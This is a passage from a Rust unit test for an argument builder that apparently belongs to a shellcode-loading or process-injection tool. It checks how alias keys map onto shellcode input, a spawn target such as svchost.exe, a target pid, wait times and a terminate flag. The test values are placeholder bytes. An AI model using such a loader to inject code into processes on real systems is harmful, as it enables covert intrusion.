            from_aliases["excuteFile"],
            r"C:\Windows\System32\svchost.exe"
        );
        assert_eq!(from_aliases["pid"], 2468);
        assert_eq!(from_aliases["readWaitTime"], 4200);
        assert_eq!(from_aliases["terminate"], true);

        let from_more_aliases = build_shellcode_load_args(&json!({
            "shellcode_file": "/tmp/payload.bin",
            "excute_file": "a.exe",
            "read_wait": 1200,
        }))
        .unwrap();
        assert_eq!(from_more_aliases["shellcodeFile"], "/tmp/payload.bin");
        assert_eq!(from_more_aliases["excuteFile"], "a.exe");
        assert_eq!(from_more_aliases["readWaitTime"], 1200);

        let from_execute_and_wait_ms = build_shellcode_load_args(&json!({
            "shellcode_base64": "kJA=",
            "execute_file": "b.exe",
            "wait_ms": 1800,
        }))
        .unwrap();
        assert_eq!(from_execute_and_wait_ms["excuteFile"], "b.exe");
        assert_eq!(from_execute_and_wait_ms["readWaitTime"], 1800);

        let from_read_wait_ms = build_shellcode_load_args(&json!({
            "shellcode_base64": "kJA=",
            "read_wait_ms": 2200,
        }))
        .unwrap();
        assert_eq!(from_read_wait_ms["readWaitTime"], 2200);

        let preserved = build_shellcode_load_args(&json!({
            "shellcodeBase64": "AQID",
            "shellcode_base64": "kJA=",
            "shellcode_b64": "BAUG",
            "shellcodeHex": "AABB",
            "shellcode_hex": "CCDD",
            "hex": "EEFF",
            "shellcodeFile": "keep.bin",
            "shellcode_file": "drop1.bin",
            "file": "drop2.bin",
            "type": "local",
            "mode": "spawn",
            "excuteFile": "keep.exe",
            "excute_file": "drop1.exe",
            "execute_file": "drop2.exe",
            "spawn_to": "drop3.exe",
            "pid": 1234,
            "process_id": 5678,
            "target_pid": 9012,
            "readWaitTime": 0,
            "read_wait_ms": 2500,
            "read_wait": 3500,
            "wait_ms": 4500,
            "timeout": 5500,
            "terminate": false,
            "kill_after": true,
        }))
        .unwrap();
        assert_eq!(preserved["shellcodeBase64"], "AQID");
        assert_eq!(preserved["shellcodeHex"], "AABB");
        assert_eq!(preserved["shellcodeFile"], "keep.bin");
        assert_eq!(preserved["type"], "local");
        assert_eq!(preserved["excuteFile"], "keep.exe");
        assert_eq!(preserved["pid"], 1234);
        assert_eq!(preserved["readWaitTime"], 0);
        assert_eq!(preserved["terminate"], false);
    }
}
